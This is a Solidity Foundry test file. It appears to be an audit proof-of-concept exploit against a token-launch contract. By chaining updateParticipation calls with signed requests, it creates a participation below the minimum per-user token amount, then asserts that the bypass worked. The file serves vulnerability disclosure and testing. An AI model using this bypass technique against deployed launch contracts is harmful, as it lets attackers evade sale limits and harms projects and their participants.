// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_128_L05_r2 is ExhibitHarness {
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _attacker(attacker);
        _impact("token_decimals", 18);

        _setupLaunchGroup();
        _fundAttacker();

        bytes32 id1 = keccak256("p1");
        bytes32 id2 = keccak256("p2");
        bytes32 id3 = keccak256("p3");
        bytes32 id4 = keccak256("p4");

        _participate(id1, 2500e18);
        _update(id1, id2, 2500e18);
        _update(id1, id3, 500e18);

        UpdateParticipationRequest memory req = _updateReq(id3, id4, 1e18);
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        bool ok = _bypass(
            "update participation below minTokenAmountPerUser",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (req, sig))
        );
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        ParticipationInfo memory info = launch.getParticipationInfo(id4);
        assertEq(info.tokenAmount, 1e18, "sub-min participation not created");
        assertLt(info.tokenAmount, 500e18, "participation not below min");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId),
            2501e18,
            "aggregate token amount wrong"
        );
    }

    function _fundAttacker() private {
        vm.prank(admin.addr);
        currency.transfer(attacker, 3000e18);
    }

    function _participate(bytes32 id, uint256 amount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: id,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(bytes32 prevId, bytes32 newId, uint256 amount) private {
        UpdateParticipationRequest memory req = _updateReq(prevId, newId, amount);
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }

    function _updateReq(bytes32 prevId, bytes32 newId, uint256 amount)
        private
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
